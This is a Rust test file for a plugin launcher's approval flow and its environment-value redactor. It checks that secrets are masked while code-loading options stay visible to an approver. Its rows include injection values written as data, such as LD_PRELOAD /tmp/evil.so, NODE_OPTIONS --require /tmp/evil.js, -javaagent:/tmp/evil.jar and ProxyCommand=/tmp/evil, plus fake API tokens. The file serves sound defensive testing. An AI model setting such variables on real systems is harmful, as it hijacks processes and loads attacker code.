/// only over an approved one. Enrolled, a launch the scan adopted unapproved
/// stays pending for « Approuver », which shows it whole, whether the save
/// sends its env or its arguments; with no authenticator, the save approves
/// its own as before.
#[tokio::test]
async fn a_proven_save_never_approves_a_pending_launch() {
    if crate::own_process::delegated(
        module_path!(),
        "a_proven_save_never_approves_a_pending_launch",
    ) {
        return;
    }
    let h = harness().await;
    let pending = |id: &str| {
        let env = [("R9_PLAIN", "1")];
        (h.config(id, "manual-r9", &env, HostSyncMode::None), false)
    };
    let ids = ["cfg-r9-open", "cfg-r9-env", "cfg-r9-args"];
    let configs = ids.into_iter().map(pending).collect();
    h.seed(vec![manual("manual-r9", "true")], configs).await;
    let mut codes = Vec::new();
    for (id, body) in [
        ("cfg-r9-open", json!({"env": {"R9_PLAIN": "2"}})),
        ("cfg-r9-env", json!({"env": {"R9_PLAIN": "2"}})),
        ("cfg-r9-args", json!({"args_override": ["-c", "exit 0"]})),
    ] {
        let enrolled = id != "cfg-r9-open";
        if enrolled && codes.is_empty() {
            codes = h.enrol();
        }
        let path = format!("/api/mcps/configs/{id}");
        let code = codes.pop();
        let (status, answer) = h
            .send_with("PATCH", &path, Some(body), code.as_deref())
            .await;
        assert_eq!(
            (status, answer["success"].clone()),
            (200, json!(true)),
            "{id}: {answer}"
        );
        assert_eq!(h.approved(id).await, !enrolled, "{id}");
    }
}

/// A key, a value, what an approval shows of it, the secrets no 4
/// characters of which it shows, and the steering it shows whole.
type Row<'a> = (&'a str, String, String, Vec<&'a str>, Vec<&'a str>);

fn assert_rows(rows: &[Row]) {
    for (key, value, expected, secrets, steering) in rows {
        let (shown, masked) = kronn::core::plugin_launch::shown_env_value(key, value);
        assert_eq!(&shown, expected, "{key}={value:?}");
        assert_eq!(masked, shown != *value, "{key}={value:?}");
        for secret in secrets {
            assert!(value.contains(secret), "{key}={value:?} holds {secret}");
            // A window the value also holds outside the secret is no leak.
            let rest = value.replace(secret, "");
            let chars: Vec<char> = secret.chars().collect();
            for window in chars.windows(4) {
                let window: String = window.iter().collect();
                assert!(
                    shown.matches(&window).count() <= rest.matches(&window).count(),
                    "{key}={value:?} -> {shown:?} shows {window}"
                );
            }
        }
        for steer in steering {
            assert!(shown.contains(steer), "{key}={value:?} -> {shown:?}");
        }
    }
}

/// Claude round 6 and Argon F1 to F5: the review's 50 shapes (R6-D), its
/// 10 secrets starting with `-` (R6-O), the program flags the redactor
/// reads (R6-P), and the shapes of the earlier rounds. A command line a
/// shell and getopt read is keyed `RUN_CMD` (round 8: `NODE_OPTIONS` reads
/// as Node splits it).
#[test]
fn every_shape_of_the_reviews_shows_as_its_row_says() {
    let gh = "ghp_0123456789abcdefABCDEF0123456789abcd";
    let sk = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
    let m = kronn::models::MASKED_VALUE;
    let rows: Vec<Row> = vec![
        (
            "GIT_SSH_COMMAND",
            "sshpass -pSshPw9x ssh host".into(),
            format!("sshpass -p{m} ssh host"),
            vec!["SshPw9x"],
            vec!["sshpass", "ssh host"],
        ),
        (
            "RUN_CMD",
            "mysql -pMyPw9xq -h db".into(),
            format!("mysql -p{m} -h db"),
            vec!["MyPw9xq"],
            vec!["mysql", "-h db"],
        ),
        (
            "RUN_CMD",
            "redis-cli -aRedisPw9x ping".into(),
            format!("redis-cli -a{m} ping"),
            vec!["RedisPw9x"],
            vec!["redis-cli", "ping"],
        ),
        (
            "RUN_CMD",
            "curl -suadmin:CurlPw9x https://x.example".into(),
            format!("curl -s{m} https://x.example"),
            vec!["CurlPw9x"],
            vec!["curl", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "curl -UproxyU:ProxPw9x https://x.example".into(),
            format!("curl -U{m} https://x.example"),
            vec!["ProxPw9x"],
            vec!["curl", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "curl -Ecert.pem:CertPw9x https://x.example".into(),
            format!("curl -Ecert.pem:{m} https://x.example"),
            vec!["CertPw9x"],
            vec!["curl", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "docker login -p DockPw9x reg.example".into(),
            format!("docker login -p {m} reg.example"),
            vec!["DockPw9x"],
            vec!["docker login", "reg.example"],
        ),
        (
            "RUN_CMD",
            "token=`SecretA9 -SecretB9`".into(),
            m.to_string(),
            vec!["SecretA9", "SecretB9"],
            vec![],
        ),
        (
            "RUN_CMD",
            "--api-key \"a\\\" -SecretTail99\"".into(),
            format!("--api-key {m}"),
            vec!["SecretTail99"],
            vec!["--api-key"],
        ),
        (
            "APP_CONFIG",
            "{\"value\": \"MySecret99\", \"name\": \"DB_PASSWORD\"}".into(),
            format!("{{\"value\": \"{m}\", \"name\": \"DB_PASSWORD\"}}"),
            vec!["MySecret99"],
            vec!["DB_PASSWORD"],
        ),
        (
            "APP_CONFIG",
            "{\"secrets\": {\"x\": \"NestSec1x\", \"y\": \"NestSec2y\"}}".into(),
            format!("{{\"secrets\": {m} \"{m}\", \"y\": \"{m}\"}}}}"),
            vec!["NestSec1x", "NestSec2y"],
            vec!["secrets"],
        ),
        (
            "APP_CONFIG",
            "value: MySecret98\nname: DB_PASSWORD".into(),
            format!("value: {m}\nname: DB_PASSWORD"),
            vec!["MySecret98"],
            vec!["DB_PASSWORD"],
        ),
        (
            "https_proxy",
            "user:Pass@Word99@proxy.example:3128".into(),
            format!("user:{m}@proxy.example:3128"),
            vec!["Pass@Word99"],
            vec!["proxy.example:3128"],
        ),
        (
            "ALL_PROXY",
            "socks5://user:Pass@Word98@proxy.example:1080".into(),
            format!("socks5://user:{m}@proxy.example:1080"),
            vec!["Pass@Word98"],
            vec!["socks5://user:", "proxy.example:1080"],
        ),
        (
            "DATABASE_URL",
            "postgres://user:Pass@Word97@db.example:5432/app".into(),
            format!("postgres://user:{m}@db.example:5432/app"),
            vec!["Pass@Word97"],
            vec!["db.example:5432/app"],
        ),
        (
            "LD_PRELOAD",
            "x:/tmp/evil.so:@y".into(),
            "x:/tmp/evil.so:@y".into(),
            vec![],
            vec!["/tmp/evil.so"],
        ),
        (
            "PATH",
            "x:/tmp/evil-bin:/usr/bin:@y".into(),
            "x:/tmp/evil-bin:/usr/bin:@y".into(),
            vec![],
            vec!["/tmp/evil-bin", "/usr/bin"],
        ),
        (
            "LD_PRELOAD",
            "password=x:/tmp/evil.so".into(),
            format!("password={m}:/tmp/evil.so"),
            vec![],
            vec!["/tmp/evil.so"],
        ),
        (
            "PATH",
            "password=x:/tmp/evil-bin".into(),
            format!("password={m}:/tmp/evil-bin"),
            vec![],
            vec!["/tmp/evil-bin"],
        ),
        (
            "NODE_OPTIONS",
            "--api-key=\"a\\\" b\" --require /tmp/evil.js".into(),
            format!("--api-key={m} --require /tmp/evil.js"),
            vec![],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "--api-key \"a\\\" b\" --require /tmp/evil.js".into(),
            format!("--api-key {m} --require /tmp/evil.js"),
            vec![],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "PATH",
            "/usr/bin:user:ColonPw4x@host.example".into(),
            "/usr/bin:user:ColonPw4x@host.example".into(),
            vec![],
            vec!["/usr/bin"],
        ),
        (
            "https_proxy",
            "pu:ProxyPw2x@proxy.example:3128".into(),
            format!("pu:{m}@proxy.example:3128"),
            vec!["ProxyPw2x"],
            vec!["proxy.example:3128"],
        ),
        (
            "npm_config_proxy",
            "pu:ProxyPw4x@proxy.example:3128".into(),
            format!("pu:{m}@proxy.example:3128"),
            vec!["ProxyPw4x"],
            vec!["proxy.example:3128"],
        ),
        (
            "LD_PRELOAD",
            "--api-key /tmp/evil-decoy2.so".into(),
            "--api-key /tmp/evil-decoy2.so".into(),
            vec![],
            vec!["/tmp/evil-decoy2.so"],
        ),
        (
            "LD_PRELOAD",
            "token: /tmp/evil-decoy3.so".into(),
            "token: /tmp/evil-decoy3.so".into(),
            vec![],
            vec!["/tmp/evil-decoy3.so"],
        ),
        (
            "LD_PRELOAD",
            "password= /tmp/evil-decoy4.so".into(),
            "password= /tmp/evil-decoy4.so".into(),
            vec![],
            vec!["/tmp/evil-decoy4.so"],
        ),
        (
            "NODE_OPTIONS",
            "--api-key=\"QuoteA1x QuoteB2x QuoteC3x\"".into(),
            format!("--api-key={m}"),
            vec!["QuoteA1x", "QuoteB2x", "QuoteC3x"],
            vec!["--api-key="],
        ),
        (
            "NODE_PATH",
            "https://m2user:M2SplitPw8@npm.m2.example/lib".into(),
            format!("https://m2user:{m}@npm.m2.example/lib"),
            vec!["M2SplitPw8"],
            vec!["npm.m2.example/lib"],
        ),
        (
            "PYTHONPATH",
            "https://r4user:R4PassWord9@pypi.r4.example/simple".into(),
            format!("https://r4user:{m}@pypi.r4.example/simple"),
            vec!["R4PassWord9"],
            vec!["pypi.r4.example/simple"],
        ),
        (
            "PATH",
            "/usr/bin:redis://:RedisPw5x@cache.example:6379/0".into(),
            format!("/usr/bin:redis://:{m}@cache.example:6379/0"),
            vec!["RedisPw5x"],
            vec!["/usr/bin", "cache.example:6379/0"],
        ),
        (
            "LD_PRELOAD",
            "/tmp/a.so:ftp://u:FtpPw3x@h.example/b.so".into(),
            format!("/tmp/a.so:ftp://u:{m}@h.example/b.so"),
            vec!["FtpPw3x"],
            vec!["/tmp/a.so", "h.example/b.so"],
        ),
        (
            "NODE_PATH",
            format!("https://{gh}@github.com/x"),
            format!("https://{m}github.com/x"),
            vec![&gh[4..]],
            vec!["github.com/x"],
        ),
        (
            "NODE_OPTIONS",
            "--require /tmp/evil.js".into(),
            "--require /tmp/evil.js".into(),
            vec![],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "NODE_OPTIONS",
            "--import=/tmp/evil.mjs".into(),
            "--import=/tmp/evil.mjs".into(),
            vec![],
            vec!["--import=/tmp/evil.mjs"],
        ),
        (
            "NODE_OPTIONS",
            "-r /tmp/evil.js".into(),
            "-r /tmp/evil.js".into(),
            vec![],
            vec!["-r /tmp/evil.js"],
        ),
        (
            "NODE_OPTIONS",
            "-r/tmp/evil.js".into(),
            "-r/tmp/evil.js".into(),
            vec![],
            vec!["-r/tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "--api-key --require=/tmp/evil.js".into(),
            format!("--api-key {m}"),
            vec![],
            vec!["--api-key"],
        ),
        (
            "NODE_OPTIONS",
            format!("--api-key={gh} --require /tmp/evil.js"),
            format!("--api-key={m} --require /tmp/evil.js"),
            vec![&gh[4..]],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "--password = hunter2pw --require /tmp/evil.js".into(),
            format!("--password = {m} --require /tmp/evil.js"),
            vec!["hunter2pw"],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "{\"password\": \"JsonPw9x\"} --require /tmp/evil.js".into(),
            format!("{{\"password\": {m} --require /tmp/evil.js"),
            vec!["JsonPw9x"],
            vec!["--require /tmp/evil.js"],
        ),
        (
            "LD_LIBRARY_PATH",
            "password=x:/tmp/evil-lib".into(),
            format!("password={m}:/tmp/evil-lib"),
            vec![],
            vec!["/tmp/evil-lib"],
        ),
        (
            "DYLD_LIBRARY_PATH",
            "--api-key /tmp/evil-lib".into(),
            "--api-key /tmp/evil-lib".into(),
            vec![],
            vec!["/tmp/evil-lib"],
        ),
        (
            "GEM_PATH",
            "token: /tmp/evil-gems".into(),
            "token: /tmp/evil-gems".into(),
            vec![],
            vec!["/tmp/evil-gems"],
        ),
        (
            "RUN_CMD",
            "--token-file /run/secrets/tokfile".into(),
            format!("--token-file {m}"),
            vec![],
            vec!["--token-file"],
        ),
        (
            "NPM_SPEC",
            "npm:@scope/pkg@1.0.0".into(),
            "npm:@scope/pkg@1.0.0".into(),
            vec![],
            vec!["npm:@scope/pkg@1.0.0"],
        ),
        (
            "CONTACT",
            "ops@example.com".into(),
            "ops@example.com".into(),
            vec![],
            vec!["ops@example.com"],
        ),
        (
            "HTTPS_PROXY",
            "http://proxy.example:3128".into(),
            "http://proxy.example:3128".into(),
            vec![],
            vec!["http://proxy.example:3128"],
        ),
        (
            "NO_PROXY",
            "localhost,.example.net,10.0.0.0/8".into(),
            "localhost,.example.net,10.0.0.0/8".into(),
            vec![],
            vec!["localhost,.example.net,10.0.0.0/8"],
        ),
        (
            "PIP_INDEX_URL",
            "https://pypi.example/simple".into(),
            "https://pypi.example/simple".into(),
            vec![],
            vec!["https://pypi.example/simple"],
        ),
        (
            "RUN_CMD",
            "--api-key -Xy7SecretKey9".into(),
            format!("--api-key {m}"),
            vec!["Xy7SecretKey9"],
            vec!["--api-key"],
        ),
        (
            "NODE_OPTIONS",
            "--api-key=-Xy7SecretKey8".into(),
            format!("--api-key={m}"),
            vec!["Xy7SecretKey8"],
            vec!["--api-key="],
        ),
        (
            "RUN_CMD",
            "--token -Xy7SecretKey7 --require /tmp/evil.js".into(),
            format!("--token {m} --require /tmp/evil.js"),
            vec!["Xy7SecretKey7"],
            vec!["--token", "--require /tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "--api-key --require=/tmp/evil.js".into(),
            format!("--api-key {m}"),
            vec![],
            vec!["--api-key"],
        ),
        (
            "RUN_CMD",
            "--api-key \"-Xy7SecretKey6\"".into(),
            format!("--api-key {m}"),
            vec!["Xy7SecretKey6"],
            vec!["--api-key"],
        ),
        (
            "JAVA_TOOL_OPTIONS",
            "-Dpassword -javaagent:/tmp/evil.jar".into(),
            "-Dpassword -javaagent:/tmp/evil.jar".into(),
            vec![],
            vec!["-Dpassword -javaagent:/tmp/evil.jar"],
        ),
        (
            "JAVA_TOOL_OPTIONS",
            "-Dapi.key= -javaagent:/tmp/evil.jar".into(),
            "-Dapi.key= -javaagent:/tmp/evil.jar".into(),
            vec![],
            vec!["-Dapi.key= -javaagent:/tmp/evil.jar"],
        ),
        (
            "NODE_OPTIONS",
            "--no-token --require=/tmp/evil.js".into(),
            "--no-token --require=/tmp/evil.js".into(),
            vec![],
            vec!["--no-token --require=/tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "tool --password -- --require=/tmp/evil.js".into(),
            format!("tool --password {m} --require=/tmp/evil.js"),
            vec![],
            vec!["tool --password", "--require=/tmp/evil.js"],
        ),
        (
            "RUN_CMD",
            "sshpass -p -Xy7SecretKey5 ssh host".into(),
            format!("sshpass -p {m} ssh host"),
            vec!["Xy7SecretKey5"],
            vec!["sshpass -p", "ssh host"],
        ),
        (
            "RUN_CMD",
            "sshpass -p SshSep9x ssh host".into(),
            format!("sshpass -p {m} ssh host"),
            vec!["SshSep9x"],
            vec!["sshpass -p", "ssh host"],
        ),
        (
            "RUN_CMD",
            "redis-cli -a RedisSep9x ping".into(),
            format!("redis-cli -a {m} ping"),
            vec!["RedisSep9x"],
            vec!["redis-cli -a", "ping"],
        ),
        (
            "RUN_CMD",
            "redis-cli --pass RedisSep8x ping".into(),
            format!("redis-cli --pass {m} ping"),
            vec!["RedisSep8x"],
            vec!["redis-cli --pass", "ping"],
        ),
        (
            "RUN_CMD",
            "curl -u admin:CurlSep9x https://x.example".into(),
            format!("curl -u {m} https://x.example"),
            vec!["CurlSep9x"],
            vec!["curl -u", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "curl --user admin:CurlSep8x https://x.example".into(),
            format!("curl --user {m} https://x.example"),
            vec!["CurlSep8x"],
            vec!["curl --user", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "curl -U proxyU:ProxSep9x https://x.example".into(),
            format!("curl -U {m} https://x.example"),
            vec!["ProxSep9x"],
            vec!["curl -U", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "curl --proxy-user proxyU:ProxSep8x https://x.example".into(),
            format!("curl --proxy-user {m} https://x.example"),
            vec!["ProxSep8x"],
            vec!["curl --proxy-user", "https://x.example"],
        ),
        (
            "RUN_CMD",
            "mysql --password MySep8x -h db".into(),
            format!("mysql --password {m} -h db"),
            vec!["MySep8x"],
            vec!["mysql --password", "-h db"],
        ),
        (
            "RUN_CMD",
            "psql postgresql://u:PgSep9x@h/db".into(),
            format!("psql postgresql://u:{m}@h/db"),
            vec!["PgSep9x"],
            vec!["psql postgresql://u:", "@h/db"],
        ),
        (
            "NODE_PATH",
            "https://u:P@h/lib".into(),
            format!("https://u:{m}@h/lib"),
            vec![],
            vec!["h/lib"],
        ),
        (
            "LD_PRELOAD",
            "/tmp/a.so:ftp://u:P@h/b.so".into(),
            format!("/tmp/a.so:ftp://u:{m}@h/b.so"),
            vec![],
            vec!["/tmp/a.so", "h/b.so"],
        ),
        (
            "JDK_JAVA_OPTIONS",
            "-Dtoken=JvmTok9x -javaagent:/tmp/evil.jar".into(),
            format!("-Dtoken={m} -javaagent:/tmp/evil.jar"),
            vec!["JvmTok9x"],
            vec!["-Dtoken=", "-javaagent:/tmp/evil.jar"],
        ),
        (
            "_JAVA_OPTIONS",
            "-Djavax.net.ssl.keyStorePassword=hunter2pw -javaagent:/tmp/evil.jar".into(),
            format!("-Djavax.net.ssl.keyStorePassword={m} -javaagent:/tmp/evil.jar"),
            vec!["hunter2pw"],
            vec!["-javaagent:/tmp/evil.jar"],
        ),
        (
            "RUN_CMD",
            "--title=token: --require /tmp/evil.js".into(),
            m.to_string(),
            vec![],
            vec![],
        ),
        (
            "NODE_OPTIONS",
            format!("--require=/tmp/{gh}.js"),
            format!("--require={m}"),
            vec![&gh[4..]],
            vec!["--require="],
        ),
        (
            "RUBYOPT",
            format!("-r/tmp/{gh}"),
            format!("-r{m}"),
            vec![&gh[4..]],
            vec!["-r"],
        ),
        (
            "LD_PRELOAD",
            format!("/tmp/{sk}.so"),
            format!("/tmp/{m}.so"),
            vec![&sk[13..]],
            vec!["/tmp/", ".so"],
        ),
        (
            "PERL5OPT",
            "-Mstrict --password=hunterQuoted7".into(),
            format!("-Mstrict --password={m}"),
            vec!["hunterQuoted7"],
            vec!["-Mstrict --password="],
        ),
        (
            "PATH",
            format!("/opt/{gh}/bin:/usr/bin"),
            format!("/opt/{m}/bin:/usr/bin"),
            vec![&gh[4..]],
            vec!["/bin:/usr/bin"],
        ),
        (
            "RUN_CMD",
            "--api-key short1 --require=/tmp/evil.js".into(),
            format!("--api-key {m} --require=/tmp/evil.js"),
            vec!["short1"],
            vec!["--require=/tmp/evil.js"],
        ),
        (
            "BASH_ENV",
            "/tmp/m.sh\n--api-key\nnewlineSecret5555".into(),
            m.to_string(),
            vec!["newlineSecret5555"],
            vec![],
        ),
        (
            "NODE_OPTIONS",
            "-uabcd1234".into(),
            format!("-u{m}"),
            vec!["abcd1234"],
            vec!["-u"],
        ),
        (
            "ALL_PROXY",
            "socks5://proxy.example:1080/?token=abc12".into(),
            format!("socks5://proxy.example:1080/?token={m}"),
            vec!["abc12"],
            vec!["socks5://proxy.example:1080/?token="],
        ),
        (
            "RUN_CMD",
            "-HAuthorization:Bearer r6Tok.leakedPart".into(),
            format!("-HAuthorization:Bearer {m}"),
            vec!["r6Tok", "leakedPart"],
            vec!["-HAuthorization:Bearer"],
        ),
        (
            "NODE_OPTIONS",
            "-ur6User:r6Pass/leakedPart".into(),
            format!("-u{m}"),
            vec!["r6User", "r6Pass", "leakedPart"],
            vec![],
        ),
        (
            "NODE_OPTIONS",
            "token:\"r6Pass,leakedPart\"".into(),
            format!("token:\"{m}\""),
            vec!["r6Pass", "leakedPart"],
            vec!["token:"],
        ),
        (
            "RUN_CMD",
            "Authorization: Basic dXNlcjpwYXNz".into(),
            format!("Authorization: Basic {m}"),
            vec!["dXNlcjpwYXNz"],
            vec!["Authorization: Basic"],
        ),
        (
            "RUN_CMD",
            format!("--password myPrefix/{sk}"),
            format!("--password {m}"),
            vec!["myPrefix", &sk[13..]],
            vec!["--password"],
        ),
        (
            "NODE_OPTIONS",
            "-u\"qk:A1x9 B2x9\" --x".into(),
            format!("-u{m} --x"),
            vec!["A1x9", "B2x9"],
            vec!["--x"],
        ),
        (
            "NPM_CONFIG_REGISTRY",
            "git@github.com:org/repo.git".into(),
            "git@github.com:org/repo.git".into(),
            vec![],
            vec!["git@github.com:org/repo.git"],
        ),
        (
            "NPM_CONFIG_REGISTRY",
            "https://registry.example:4873/@scope/pkg".into(),
            "https://registry.example:4873/@scope/pkg".into(),
            vec![],
            vec!["https://registry.example:4873/@scope/pkg"],
        ),
        (
            "GIT_SSH_COMMAND",
            "ssh -o ProxyCommand=/tmp/evil".into(),
            "ssh -o ProxyCommand=/tmp/evil".into(),
            vec![],
            vec!["ssh -o ProxyCommand=/tmp/evil"],
        ),
    ];
    assert_eq!(
        rows.len(),
        92,
        "R6-D 50, R6-O 10, R6-P 9, earlier rounds 23"
    );
    assert_rows(&rows);
}
